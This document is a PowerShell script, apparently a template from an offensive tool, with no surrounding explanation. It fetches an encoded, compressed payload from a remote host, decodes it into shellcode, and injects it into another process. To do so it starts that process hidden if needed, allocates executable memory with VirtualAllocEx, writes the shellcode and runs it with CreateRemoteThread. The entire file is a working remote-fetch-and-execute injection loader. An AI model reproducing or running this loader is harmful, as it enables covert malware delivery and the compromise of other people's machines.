$data = (Invoke-WebRequest -Uri "http://{http_ip}:{http_port}/{payload_file}" -UseBasicParsing).Content;
$decodedBytes = [Convert]::FromBase64String($data);
$inputStream = New-Object System.IO.MemoryStream(, $decodedBytes);
$gzipStream = New-Object System.IO.Compression.GzipStream($inputStream, [System.IO.Compression.CompressionMode]::Decompress);
$decompressedStream = New-Object System.IO.MemoryStream;
$gzipStream.CopyTo($decompressedStream);
$shellcode = $decompressedStream.ToArray();
$process_name = "{process_name}"
$procid = (Get-Process -Name $process_name).Id
if (-not $procid) {
    Start-Process -WindowStyle Hidden -FilePath $process_name
    Start-Sleep -Seconds 2
    $procid = (Get-Process -Name $process_name).Id
}
if ($procid -is [array]) {
    $procid = $procid[0]
}
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;

public class Kernel32 {
    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern IntPtr OpenProcess(int dwDesiredAccess, bool bInheritHandle, int dwProcessId);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern IntPtr VirtualAllocEx(IntPtr hProcess, IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, uint nSize, out int lpNumberOfBytesWritten);

    [DllImport("kernel32.dll")]
    public static extern IntPtr CreateRemoteThread(IntPtr hProcess, IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool CloseHandle(IntPtr hObject);
}
"@ -Language CSharp

$PROCESS_ALL_ACCESS = 0x1F0FFF
$MEM_COMMIT = 0x1000
$MEM_RESERVE = 0x2000
$PAGE_EXECUTE_READWRITE = 0x40

$hProcess = [Kernel32]::OpenProcess($PROCESS_ALL_ACCESS, $false, $procid)
if ($hProcess -eq [IntPtr]::Zero) {
    Write-Error "Failed to open process." 
    return
}
$size = $shellcode.Length
$addr = [Kernel32]::VirtualAllocEx($hProcess, [IntPtr]::Zero, [uint32]$size, $MEM_COMMIT -bor $MEM_RESERVE, $PAGE_EXECUTE_READWRITE)
if ($addr -eq [IntPtr]::Zero) {
    Write-Error "Failed to allocate memory in the target process."
    [Kernel32]::CloseHandle($hProcess)
    return
}
$out = 0
$result = [Kernel32]::WriteProcessMemory($hProcess, $addr, $shellcode, [uint32]$size, [ref]$out)
if (-not $result) {
    Write-Error "Failed to write shellcode to the target process."
    [Kernel32]::CloseHandle($hProcess)
    return
}
$thread = [Kernel32]::CreateRemoteThread($hProcess, [IntPtr]::Zero, 0, $addr, [IntPtr]::Zero, 0, [IntPtr]::Zero)
if ($thread -eq [IntPtr]::Zero) {
    Write-Error "Failed to create remote thread in the target process."
    return
}
[Kernel32]::CloseHandle($hProcess)
Write-Output "[+] Shellcode injected successfully into $process_name"